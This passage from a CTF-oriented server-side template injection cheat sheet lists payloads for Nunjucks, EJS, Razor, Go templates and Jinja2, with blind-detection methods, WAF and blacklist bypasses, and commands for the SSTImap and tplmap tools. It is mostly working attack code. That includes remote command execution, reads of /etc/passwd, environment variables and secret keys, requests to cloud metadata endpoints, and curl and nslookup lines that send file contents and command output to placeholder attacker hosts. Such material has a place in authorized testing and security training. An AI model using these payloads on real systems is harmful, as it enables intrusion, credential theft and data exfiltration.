{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}

# Via constructor:
{{''.__proto__.constructor.constructor("return process.env.FLAG")()}}
{{[].pop.constructor('return process.env')()}}

# Globals access:
{{global.process.env}}
{{global.process.mainModule.require('fs').readFileSync('/flag').toString()}}
```

**EJS:**
```
# EJS is rarely injectable but:
<%= require('child_process').execSync('id') %>
<%- include('/etc/passwd') %>
<% var x = require('fs').readFileSync('/flag'); %><%= x %>
```

---

## 18. Razor Pages (.NET)

```
# Detection:
@(7*7)               → 49
@{var x = 7*7;}@x    → 49

# C# code execution:
@{
  var proc = System.Diagnostics.Process.Start("cmd.exe", "/c id");
}

# File read:
@System.IO.File.ReadAllText("/etc/passwd")
@System.IO.File.ReadAllText(@"C:\flag.txt")

# Environment:
@System.Environment.GetEnvironmentVariables()
@System.Environment.GetEnvironmentVariable("FLAG")

# Via reflection:
@{
  var t = Type.GetType("System.Diagnostics.Process");
  var m = t.GetMethod("Start", new[]{typeof(string),typeof(string)});
  m.Invoke(null, new object[]{"cmd.exe","/c calc"});
}
```

---

## 19. Go Templates

```
# Go's html/template has auto-escaping but text/template doesn't

# Detection:
{{.}}           → renders current context object
{{7}}           → 7 (not eval — Go templates don't eval math)

# Info leak via context:
{{.}}           → entire data struct
{{.Flag}}       → specific field
{{.Config.Secret}}

# Function calls (only registered functions):
{{call .Func "arg"}}

# Go template injection is about info disclosure, not RCE
# unless custom dangerous functions are registered
# Look for: custom template FuncMap with exec/eval

# Template includes:
{{template "other" .}}
{{block "name" .}} ... {{end}}

# Conditional extraction:
{{if .IsAdmin}}{{.SecretKey}}{{end}}
```

---

## 20. Blind SSTI — Full Methodology

### Detection (no output visible)

```
# Time-based (Python/Jinja2):
{{lipsum.__globals__['__builtins__']['__import__']('time').sleep(5)}}
# → 5 second delay confirms injection

# Time-based (Java/FreeMarker):
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("sleep 5")}

# Time-based (Ruby ERB):
<%= sleep 5 %>

# DNS OOB:
{{''.__class__.__mro__[1].__subclasses__()[258](['nslookup','YOUR.burpcollaborator.net'],stdout=-1).communicate()}}
# → DNS query to your server confirms injection + RCE

# HTTP OOB:
{{lipsum.__globals__['os'].popen('curl http://ATTACKER/$(id|base64)').read()}}
```

### Exfiltration Channels

```
# HTTP GET with command output:
{{lipsum.__globals__['os'].popen('curl http://ATTACKER/?d=$(cat /flag|base64)').read()}}

# DNS (limited to hostname length — split if needed):
{{lipsum.__globals__['os'].popen('nslookup $(cat /flag|xxd -p|head -c 60).ATTACKER').read()}}

# Delay-based (binary extraction — slow but works):
# For each bit position, check if delay occurs:
{{lipsum.__globals__['os'].popen('python3 -c "import time; f=open(\'/flag\').read(); time.sleep(5) if ord(f[0])>64 else None"').read()}}

# Error-based (if error messages reflect):
{{lipsum.__globals__['os'].popen('cat /flag').read()|int}}
# → "invalid literal for int(): FLAG{...}" reveals flag in error
```

---

## 21. Context Escape Patterns

When injection is inside a specific context (HTML attribute, JS string, comment):

```
# Inside HTML attribute:
<input value="{{injection}}">
→ Payload: "><script>{{7*7}}</script>  (break out of attribute first)

# Inside JavaScript string:
<script>var x = "{{injection}}"</script>
→ Payload: ";{{7*7}}//

# Inside HTML comment:
<!-- {{injection}} -->
→ Payload: -->{{7*7}}<!--

# Inside URL:
<a href="/path/{{injection}}">
→ Payload: {{7*7}}" class="injected

# Multi-context (injection reflected in different places):
# Try all contexts — some may not be filtered/escaped
```

---

## 22. CTF-Specific Hard Challenges & Creative Tricks

### 22.1 Hard Blacklist Scenarios (Real CTF Patterns)

**Scenario: `_` and `.` both blocked + request blocked:**
```
# Build payload using only Jinja2 globals, format, and attr:
# Step 1: get '_' from somewhere in context
{% set u = namespace.__doc__[0] %}   # namespace.__doc__ starts with...
# Actually: lipsum|string contains various chars
# Find '_' position in lipsum string:
{{(lipsum|string).index('_')}}   # find position
{% set un = (lipsum|string)[XX] %}   # extract '_'
{% set cl = un*2+'class'+un*2 %}
{{''|attr(cl)}}    # → <class 'str'>
```

**Scenario: Length-limited injection (≤ 45 chars):**
```
# Store payload in GET param, reference it in injection:
# URL: ?x=lipsum.__globals__['os'].popen('id').read()
# Injection: {{x}}   (5 chars, but x is not auto-evaluated)

# Actually use: (requires prior state or multi-step)
# Two-shot approach:
# Request 1: {% set x=... %}  (store into session or file)
# Request 2: {{x}}

# Short payloads:
{{lipsum.f.__self__._TemplateReference__context.config}}  # 58 chars...
{{config}}   # 10 chars — if not blacklisted

# With request.args:
{{request[request.args.a]}}   # 28 chars — pass a=__class__ etc.
```

**Scenario: Server-side regex strips `__`:**
```
# Unicode look-alike for underscore (U+FF3F FULLWIDTH LOW LINE):
{{''．＿＿class＿＿}}   # won't actually work in Python
# → Python only accepts ASCII identifiers

# Instead: attr() with hex escape (processed at Jinja2 level, not Python level):
{{''|attr('\x5f\x5fclass\x5f\x5f')}}
# \x5f is processed by Jinja2's string parsing BEFORE the blacklist sees __

# If blacklist runs AFTER Jinja2 processes escapes, use unicode escapes:
{{''|attr('\u005f\u005fclass\u005f\u005f')}}
```

**Scenario: WAF blocks payloads but app uses Jinja2:**
```
# Chunked encoding to bypass WAF:
# Send Transfer-Encoding: chunked
# Split payload across chunks: {{config}} → 4\r\n{{co\r\n4\r\nnfig\r\n2\r\n}}\r\n0\r\n\r\n

# HTTP parameter pollution:
?name={{config&name=}}   # some WAFs check last param only

# Case variation (Jinja2 is case-sensitive, but some WAFs aren't):
# Doesn't help for Jinja2 — it's case-sensitive

# Newlines in payload (URL-encode):
{{%0aconfig%0a}}    → {{
config
}}   # some WAFs miss multi-line

# Double URL encode (if WAF decodes once):
%7b%7bconfig%7d%7d  →  {{config}}
%257b%257bconfig%257d%257d  →  first decoded to %7b%7b then to {{
```

### 22.2 Multi-Stage / Chained SSTI

```
# Stage 1: Write Python file via file class:
{{''.__class__.__mro__[1].__subclasses__()[40]('/tmp/x.py','w').write('import os\nos.system("cat /flag > /tmp/out")\n')}}

# Stage 2: Load file:
{{config.from_pyfile('/tmp/x.py')}}

# Stage 3: Read output:
{{''.__class__.__mro__[1].__subclasses__()[40]('/tmp/out').read()}}

# Template → SSRF:
{{lipsum.__globals__['os'].popen('curl http://169.254.169.254/latest/meta-data/').read()}}

# Template → LFI:
{{lipsum.__globals__['os'].popen('cat /proc/self/environ').read()}}
{{lipsum.__globals__['os'].popen('find / -name flag* 2>/dev/null').read()}}
```

### 22.3 SSTI via Non-Obvious Sinks

```
# Email subject/body templates (Root-Me blind SSTI):
Name: {{
Surname: config}}   → combined: {{config}}

# PDF generation (wkhtmltopdf + Jinja2):
# Inject in report name / title field rendered into PDF template

# Error page templates (HTB Blueprint Heist):
# Write to error template (404.ejs) via path traversal, then trigger 404

# Log files rendered as templates:
# User-Agent header: {{7*7}}  → stored in logs → rendered as template

# Email template:
# Sender name: {{lipsum.__globals__['os'].popen('id').read()}}

# File upload filename:
# Upload file named: {{7*7}}.jpg → if filename rendered in template

# GraphQL introspection field:
# If field names rendered in templates: fieldName: {{7*7}}

# Cookie value:
# Cookie: template_name={{7*7}} → if rendered

# HTTP header reflected in template:
# X-Forwarded-For: {{7*7}} → if reflected in template
# User-Agent: {{7*7}}

# JSON body:
{"name": "{{7*7}}"}   # if JSON value passed to template

# Markdown renderer with template engine:
## Hello {{7*7}}   → if markdown then template
```

### 22.4 SSTI + Other Vulns

```
# SSTI + SSRF (access internal metadata):
{{lipsum.__globals__['urllib'].request.urlopen('http://169.254.169.254/latest/meta-data/').read()}}

# SSTI + File Read (common CTF pattern):
{{lipsum.__globals__['open']('/flag').read()}}
{{lipsum.__globals__['__builtins__']['open']('/flag').read()}}

# SSTI + Deserialization (Python pickle via template):
{{lipsum.__globals__['__builtins__']['__import__']('pickle').loads(b'payload')}}

# SSTI + Path Traversal:
{{lipsum.__globals__['open']('../../../etc/passwd').read()}}

# SSTI + Environment Variable Exfiltration:
{{lipsum.__globals__['os'].environ}}
{{lipsum.__globals__['os'].environ.get('FLAG')}}
{{lipsum.__globals__['os'].environ.get('SECRET_KEY')}}
{{lipsum.__globals__['os'].environ.get('DATABASE_URL')}}
```

### 22.5 Flag Extraction When No Shell

```
# Direct file read (no os needed):
{{lipsum.__globals__['open']('/flag.txt').read()}}
{{lipsum.__globals__['open']('/flag').read()}}
{{lipsum.__globals__['open']('/app/flag').read()}}
{{lipsum.__globals__['open']('/etc/flag').read()}}

# Find flag file:
{{lipsum.__globals__['os'].popen('find / -name "flag*" -o -name "*.flag" 2>/dev/null|head').read()}}

# Python listdir:
{{lipsum.__globals__['os'].listdir('/')}}
{{lipsum.__globals__['os'].listdir('/app')}}

# Read env (flag often in env):
{{lipsum.__globals__['os'].environ}}

# Flask config (flag sometimes stored there in CTFs):
{{config}}
{{config['FLAG']}}
{{config['SECRET']}}

# Via subclasses file IO (when lipsum.__globals__ is blocked):
# Find _io.TextIOWrapper or codecs subclass:
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'FileIO' in c.__name__ or 'Buffered' in c.__name__ %}
    {{c.__name__}}: {{loop.index}}
  {% endif %}
{% endfor %}
# Then: {{''.__class__.__mro__[1].__subclasses__()[IDX]('/flag','r').read()}}
```

---

## 23. Quick Reference — Polyglots & One-Liners

```
# SSTI polyglot (triggers error on any engine):
${{<%[%'"}}%\

# Detection battery (send one by one):
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
@(7*7)
{{7*'7'}}
${{7*7}}

# Jinja2 — shortest reliable RCE (Flask):
{{lipsum.__globals__['os'].popen('id').read()}}
{{cycler.__init__.__globals__['os'].popen('id').read()}}

# Jinja2 — bypass _ and . (via attr + hex):
{{()|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(1)|attr('\x5f\x5fsubclasses\x5f\x5f')()|attr('\x5f\x5fgetitem\x5f\x5f')(258)('id',shell=True,stdout=-1)|attr('communicate')()}}

# Jinja2 — via request.args (bypass underscore filter):
# URL: ?a=__class__&b=__mro__&c=__subclasses__&d=__init__&e=__globals__&cmd=id
{{()|attr(request.args.a)|attr(request.args.b)|attr('__getitem__')(1)|attr(request.args.c)()|attr('__getitem__')(258)|attr(request.args.d)|attr(request.args.e)|attr('__getitem__')('os')|attr('popen')(request.args.cmd)|attr('read')()}}

# Twig — sandbox bypass (block/split/map):
{%block X%}idINTIGRITIsystem{%endblock%}{%set y=block('X')|split('INTIGRITI')%}{{[y|first]|map(y|last)|join}}

# FreeMarker — no-quote RCE:
<#assign x="freemarker.template.utility.Execute"?new()>${x(9?lower_abc+4?lower_abc)}

# Velocity — no ClassTool:
#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])${$out.read()}#end

# Thymeleaf — SpringEL:
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x

# ERB:
<%= `id` %>

# Tornado:
{% import os %}{{os.popen('id').read()}}

# Nunjucks (Node):
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

---

## 24. Tooling Commands

```bash
# SSTImap — modern auto-exploit (fork of tplmap):
git clone https://github.com/vladko312/SSTImap
pip3 install -r requirements.txt
python3 sstimap.py -u 'http://TARGET/?name=*'
python3 sstimap.py -u 'http://TARGET/?name=*' --os-cmd id
python3 sstimap.py -u 'http://TARGET/?name=*' --os-shell
python3 sstimap.py -u 'http://TARGET/?name=*' -e Jinja2 --os-cmd 'cat /flag'
# POST:
python3 sstimap.py -u 'http://TARGET/' -m POST -d 'name=*&submit=true' --os-cmd id
# Custom header:
python3 sstimap.py -u 'http://TARGET/' -H 'X-Name: *' --os-cmd id
# Cookies:
python3 sstimap.py -u 'http://TARGET/' -c 'username=*' --os-cmd id

# Tplmap (older):
git clone https://github.com/epinna/tplmap
python tplmap.py -u 'http://TARGET/page?name=*'
python tplmap.py -u 'http://TARGET/page?name=*' --os-shell

# Manual fingerprint with curl:
curl -s 'http://TARGET/?x={{7*7}}'      # URL-encoded: %7b%7b7*7%7d%7d
curl -s 'http://TARGET/?x={{7*%277%27}}'  # Jinja2 vs Twig differentiator

# Burp Intruder payload list (paste in payload positions):
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
{{7*'7'}}
{{config}}
{{lipsum.__globals__['os'].popen('id').read()}}

# Find subclass index dynamically (run against live target):
# In Burp Repeater: GET /?x={{''.__class__.__mro__[1].__subclasses__()[§0§].__name__}}
# Intruder: number list 0-500, grep response for 'Popen'

# Python helper — find Popen index locally:
python3 -c "
s = ''.__class__.__mro__[1].__subclasses__()
for i,c in enumerate(s):
    if 'Popen' in c.__name__ or 'popen' in c.__name__.lower():
        print(i, c)
"

# Interactsh for blind OOB:
interactsh-client -v
# Use in payload: curl http://YOURINTERACTSH.oast.fun/?x=$(id|base64)
```

---

*Built for high-level CTF use. All payloads are for authorized security testing only.*
